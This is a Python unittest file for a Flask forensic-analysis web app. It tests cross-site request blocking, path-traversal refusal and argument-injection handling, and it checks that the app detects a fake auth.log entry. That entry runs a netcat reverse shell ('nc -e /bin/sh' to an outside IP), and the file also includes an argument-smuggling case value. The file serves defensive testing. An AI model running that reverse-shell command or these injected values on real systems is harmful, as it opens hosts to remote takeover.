import os, sys, tempfile, time, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from flask import Flask
import universal_web as W

class Web(unittest.TestCase):
    def setUp(self):
        a = Flask("t"); W.register(a); self.c = a.test_client()
    def test_other_sites_are_refused(self):
        self.assertEqual(self.c.get("/universal").status_code, 200)
        self.assertEqual(self.c.get("/universal", headers={"Host": "evil.example"}).status_code, 403)
        self.assertEqual(self.c.post("/universal/run", json={}, headers={"Origin": "http://evil.example"}).status_code, 403)
        self.assertEqual(self.c.get("/universal", headers={"Sec-Fetch-Site": "cross-site"}).status_code, 403)
        self.assertEqual(self.c.post("/universal/run", json={}, headers={"Origin": "http://localhost"}).status_code, 400)
    def test_full_run(self):
        d = tempfile.mkdtemp()
        os.makedirs(d + "/var/log"); open(d + "/var/log/auth.log", "w").write("Jan  4 10:00:00 h sudo[1]: b : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/nc -e /bin/sh 1.1.1.1 44\n")
        j = self.c.post("/universal/run", json={"evidence": d, "case": "--memory ../x"}).get_json()["id"]
        for _ in range(100):
            s = self.c.get("/universal/status/" + j).get_json()
            if s["state"] != "running": break
            time.sleep(.2)
        self.assertEqual(s["state"], "done", s["log"]); r = self.c.get(f"/universal/file/{j}/html"); self.assertIn(b"Reverse shell", r.data); r.close()
        self.assertEqual(self.c.get(f"/universal/file/{j}/../../x").status_code, 404)
        out = W.RUNS[j]["out"]; self.assertEqual(out.parent, W.HERE / "cases")
        import shutil; shutil.rmtree(out)
if __name__ == "__main__": unittest.main()
